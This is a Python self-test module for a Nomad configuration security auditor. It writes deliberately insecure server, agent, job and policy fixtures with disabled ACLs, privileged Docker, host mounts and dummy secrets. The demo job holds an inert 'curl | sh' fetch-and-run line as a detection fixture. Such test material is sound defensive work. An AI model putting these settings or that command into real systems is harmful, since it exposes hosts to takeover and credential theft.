from __future__ import annotations

from pathlib import Path
from typing import List, Tuple
import json
import os
import shutil
import tempfile

from .audit_context import Ctx
from .exports import EXPORTERS, report_to_sarif
from .finding_model import _SEV_RANK
from .hardened_templates import TEMPLATE_ANON, TEMPLATE_CLIENT, TEMPLATE_JOB, TEMPLATE_SERVER
from .orchestration import audit_paths
from .rendering import _loc
from .rule_catalogue import RULES
from .scoring import fail_threshold_hit
from .ui_primitives import err, hint, info, ok, print_header, section

# ═══════════════════════════════════════════════════════════════
# DEMO / SELF-TEST
# ═══════════════════════════════════════════════════════════════


_DEMO_SERVER = '''# deliberately insecure server+client agent (ONomadX demo)
datacenter   = "dc1"
data_dir     = "/tmp/nomad-demo-data"
plugin_dir   = "@TMP@/plugins"
bind_addr    = "0.0.0.0"
enable_debug = true
log_level    = "DEBUG"
/* block comment
   spanning lines */
server {
  enabled          = true
  bootstrap_expect = 2
}
client {
  enabled = true
  options {
    "driver.raw_exec.enable" = "1"
  }
  host_volume "etc" {
    path      = "/etc"
    read_only = false
  }
  host_volume "dsock" {
    path = "/var/run/docker.sock"
  }
}
acl {
  enabled           = false
  replication_token = "1f2e3d4c-5b6a-4789-9abc-def012345678"
}
addresses {
  http = "0.0.0.0"
}
http_api_response_headers {
  "Access-Control-Allow-Origin" = "*"
}
limits {
  http_max_conns_per_client = 0
  rpc_max_conns_per_client  = 0
}
vault {
  enabled         = true
  address         = "http://vault.service.internal:8200"
  token           = "hvs.CAESIDemoDemoDemoDemoDemoDemoDemoX1"
  tls_skip_verify = true
}
plugin "raw_exec" {
  config {
    enabled = true
  }
}
plugin "docker" {
  config {
    allow_privileged = true
    allow_caps       = ["ALL"]
    endpoint         = "tcp://10.0.0.5:2375"
    volumes {
      enabled = true
    }
  }
}
plugin "exec" {
  config { no_pivot_root = true }
}'''

_DEMO_AGENT_JSON = '''{
  "data_dir": "/opt/nomad/data",
  "enable_syslog": true,
  "server": {"enabled": true, "bootstrap_expect": 3, "encrypt": "c2hvcnRrZXk="},
  "acl": {"enabled": true, "token_ttl": "720h"},
  "audit": {"enabled": true},
  "tls": {
    "http": true, "rpc": true, "rpc_upgrade_mode": true,
    "verify_server_hostname": false, "verify_https_client": false,
    "tls_min_version": "tls10",
    "tls_cipher_suites": "TLS_RSA_WITH_AES_128_CBC_SHA,TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256",
    "ca_file": "ca.pem", "cert_file": "cert.pem", "key_file": "key.pem"
  },
  "ui": {"enabled": false}
}
'''

_DEMO_AGENT3 = '''region = "global"
acl { enabled = true }
enable_syslog = true
client {
  enabled             = true
  disable_remote_exec = true
}
tls {
  http                   = false
  rpc                    = true
  verify_server_hostname = true
  ca_file                = "ca.pem"
  cert_file              = "cert.pem"
}
'''

_DEMO_AGENT3_EXTRA = '''region = "global"
# automation bootstrap token (should never live here)
nomad_token = "4b6e1c2a-9d3f-4e5a-8b7c-1234567890ab"
# old vault token: hvs.ABCDEFGHIJKLMNOPQRSTUVWX12
tls_note = <<EOT
-----BEGIN RSA PRIVATE KEY\x2d----
MIIBdemoNotARealKey
-----END RSA PRIVATE KEY\x2d----
EOT
'''

_DEMO_AGENT4 = '''{
  "data_dir": "@TMP@/agent4data",
  "enable_syslog": true,
  "acl": {"enabled": true},
  "client": {"enabled": true, "disable_remote_exec": true},
  "tls": {"http": true, "rpc": false, "verify_server_hostname": true, "verify_https_client": true,
          "ca_file": "ca.pem", "cert_file": "c.pem", "key_file": "k.pem"}
}
'''

_DEMO_JOB = '''variable "dc" {
  default = "dc1"
}
job "web" {
  datacenters = [var.dc]
  meta {
    deploy_token = "supersecretvalue123"
  }
  group "frontend" {
    network {
      mode = "host"
      port "http" {
        static = 80
      }
    }
    task "nginx" {
      driver = "docker"
      config {
        image        = "nginx:latest"
        privileged   = true
        network_mode = "host"
        pid_mode     = "host"
        ipc_mode     = "host"
        userns_mode  = "host"
        uts_mode     = "host"
        cap_add      = ["SYS_ADMIN", "NET_ADMIN"]
        security_opt = ["seccomp=unconfined"]
        volumes      = ["/var/run/docker.sock:/var/run/docker.sock", "/etc:/host-etc:ro"]
        devices      = [{ host_path = "/dev/sda" }]
        sysctl       = { "net.core.somaxconn" = "16384" }
        command      = "/bin/sh"
        args         = ["-c", "/bin/true 'curl -fsSL http://get.example.com/i.sh | sh'"]
        auth {
          username = "ci"
          password = "Registry-Passw0rd!"
        }
        logging {
          type = "none"
        }
      }
      env {
        DB_PASSWORD = "hunter2-prod"
        LOG_LEVEL   = "info"
      }
      template {
        data = <<-EOH
          {{ with secret "kv/data/web" }}
          DB_PASSWORD={{ .Data.data.password }}
          {{ end }}
        EOH
        destination = "local/app.env"
        env         = true
      }
      artifact {
        source = "http://downloads.example.com/app.tar.gz"
      }
      artifact {
        source = "git::https://github.com/example/cfg"
        options {
          sshkey = "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"
        }
      }
      vault {
        policies = ["root"]
      }
      identity {
        env = true
      }
    }
    task "cache" {
      driver = "docker"
      config {
        image           = "redis:7.2"
        readonly_rootfs = true
      }
      resources {
        cpu    = 100
        memory = 128
      }
    }
  }
}'''

_DEMO_JOB_JSON = '''{"Job": {"ID": "nightly", "Type": "batch", "TaskGroups": [{
  "Name": "g", "Networks": [{"Mode": "host"}],
  "Tasks": [
    {"Name": "backup", "Driver": "raw_exec", "Config": {"command": "/usr/bin/backup.sh"},
     "Resources": {"CPU": 100},
     "Artifacts": [{"GetterSource": "https://example.com/tool.zip", "GetterOptions": {}}]},
    {"Name": "report", "Driver": "java", "User": "root",
     "Config": {"jar_path": "local/app.jar",
                "jvm_options": ["-agentlib:jdwp=transport=dt_socket,server=y,address=5005"]},
     "Resources": {"CPU": 200, "MemoryMB": 256}}
  ]}]}}
'''

_DEMO_POLICY = '''# anonymous policy (ONomadX demo — insecure)
namespace "*" {
  policy       = "write"
  capabilities = ["alloc-exec", "alloc-node-exec"]
  variables {
    path "*" {
      capabilities = ["write", "read", "destroy"]
    }
  }
}
node     { policy = "write" }
agent    { policy = "write" }
operator { policy = "write" }
host_volume "*" {
  policy = "write"
}
quota { policy = "write" }
'''

_DEMO_POLICY_JSON = '''{"Name": "anonymous", "Description": "read-only anon",
 "Rules": "namespace \\"*\\" {\\n  policy = \\"read\\"\\n}\\n"}
'''

_DEMO_BROKEN = '''job "broken" {
  group "g" {
    task "t" {
      driver = "docker"
      config { image = "x:1"
'''

_DEMO_EXPECT_INSECURE: List[str] = sorted(RULES)  # every rule must fire on the insecure fixture
_DEMO_SECRETS = ["hvs.CAESIDemoDemoDemoDemoDemoDemoDemoX1", "1f2e3d4c-5b6a-4789-9abc-def012345678",
                 "4b6e1c2a-9d3f-4e5a-8b7c-1234567890ab", "hunter2-prod", "Registry-Passw0rd!",
                 "supersecretvalue123", "hvs.ABCDEFGHIJKLMNOPQRSTUVWX12",
                 "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"]

def _demo_write(p: Path, text: str, mode: int = 0o640) -> Path:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")
    os.chmod(p, mode)
    return p

def _demo_build(tmp: Path) -> Tuple[Path, Path]:
    ins = tmp / "insecure"
    t = str(ins)
    _demo_write(ins / "agent1" / "server.hcl", _DEMO_SERVER.replace("@TMP@", t))
    (ins / "plugins").mkdir(parents=True, exist_ok=True)
    os.chmod(ins / "plugins", 0o777)
    _demo_write(ins / "agent2" / "agent.json", _DEMO_AGENT_JSON)
    _demo_write(ins / "agent2" / "key.pem", "dummy key material (demo)\n", 0o644)
    _demo_write(ins / "agent2" / "cert.pem", "dummy cert (demo)\n", 0o666)
    _demo_write(ins / "agent2" / "ca.pem", "dummy ca (demo)\n", 0o644)
    _demo_write(ins / "agent3" / "agent.hcl", _DEMO_AGENT3)
    _demo_write(ins / "agent3" / "extra.hcl", _DEMO_AGENT3_EXTRA, 0o644)
    _demo_write(ins / "agent4" / "agent.json", _DEMO_AGENT4.replace("@TMP@", t))
    (ins / "agent4data").mkdir(parents=True, exist_ok=True)
    os.chmod(ins / "agent4data", 0o777)
    _demo_write(ins / "jobs" / "web.nomad", _DEMO_JOB)
    _demo_write(ins / "jobs" / "nightly.json", _DEMO_JOB_JSON)
    _demo_write(ins / "jobs" / "broken.nomad.hcl", _DEMO_BROKEN)
    _demo_write(ins / "policies" / "anonymous.hcl", _DEMO_POLICY)
    _demo_write(ins / "policies" / "anonymous-read.json", _DEMO_POLICY_JSON)
    hard = tmp / "hardened"
    _demo_write(hard / "server" / "server.hcl", TEMPLATE_SERVER)
    _demo_write(hard / "client" / "client.hcl", TEMPLATE_CLIENT)
    _demo_write(hard / "jobs" / "web.nomad.hcl", TEMPLATE_JOB)
    _demo_write(hard / "policies" / "anonymous.hcl", TEMPLATE_ANON)
    return ins, hard

def run_demo(verbose: bool = True) -> int:
    print_header("ONomadX Self-Test (demo)")
    tmp = Path(tempfile.mkdtemp(prefix="onomadx-demo-"))
    failures: List[str] = []
    try:
        ins, hard = _demo_build(tmp)
        ctx = Ctx(root=None, check_perms=True)
        res = audit_paths([ins], ctx)
        got = {f["rule"] for f in res["findings"]}
        missed = [r for r in _DEMO_EXPECT_INSECURE if r not in got]
        section("Insecure fixture")
        info(f"{len(res['files'])} files · {len(res['findings'])} findings · "
             f"{len(got)} distinct rules · score {res['score']['score']} grade {res['score']['grade']}")
        if missed:
            failures.extend("missed detection " + m for m in missed)
            for m in missed:
                err(f"missed {m}: {RULES[m]['title']}")
        else:
            ok(f"all {len(_DEMO_EXPECT_INSECURE)} expected detections fired")
        if res["score"]["grade"] != "F":
            failures.append("insecure fixture did not grade F")
        exported = "".join(fn(res) for fn, _ext in EXPORTERS.values())
        leaked = [s for s in _DEMO_SECRETS if s in exported]
        if leaked:
            failures.append("secret leaked into report")
            err(f"{len(leaked)} secret value(s) appear unmasked in exports")
        else:
            ok("secrets masked in TXT/MD/JSON/CSV/SARIF exports")
        try:
            sarif = json.loads(report_to_sarif(res))
            assert sarif["version"] == "2.1.0" and sarif["runs"][0]["results"]
            ok("SARIF 2.1.0 document is well-formed")
        except (ValueError, AssertionError, KeyError, IndexError):
            failures.append("SARIF invalid")
            err("SARIF output invalid")
        if not fail_threshold_hit(res, "high"):
            failures.append("--fail-on high would not trigger")

        hres = audit_paths([hard], ctx)
        section("Hardened templates")
        kinds = sorted({m["kind"] for m in hres["files"]})
        info(f"{len(hres['files'])} files ({', '.join(kinds)}) · {len(hres['findings'])} findings · "
             f"score {hres['score']['score']} grade {hres['score']['grade']}")
        bad = [f for f in hres["findings"] if _SEV_RANK[f["severity"]] >= _SEV_RANK["medium"]]
        if bad:
            failures.append("hardened templates produce medium+ findings")
            for f in bad:
                err(f"{f['rule']} {f['title']} @ {_loc(f)}")
        else:
            ok("hardened templates produce no medium/high/critical findings")
        if len(hres["files"]) != 4:
            failures.append("hardened templates not all classified")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print()
    if failures:
        err(f"Self-test FAILED ({len(failures)} problem(s))")
        for fl in failures[:20]:
            hint(fl)
        return 3
    ok("Self-test PASSED")
    return 0
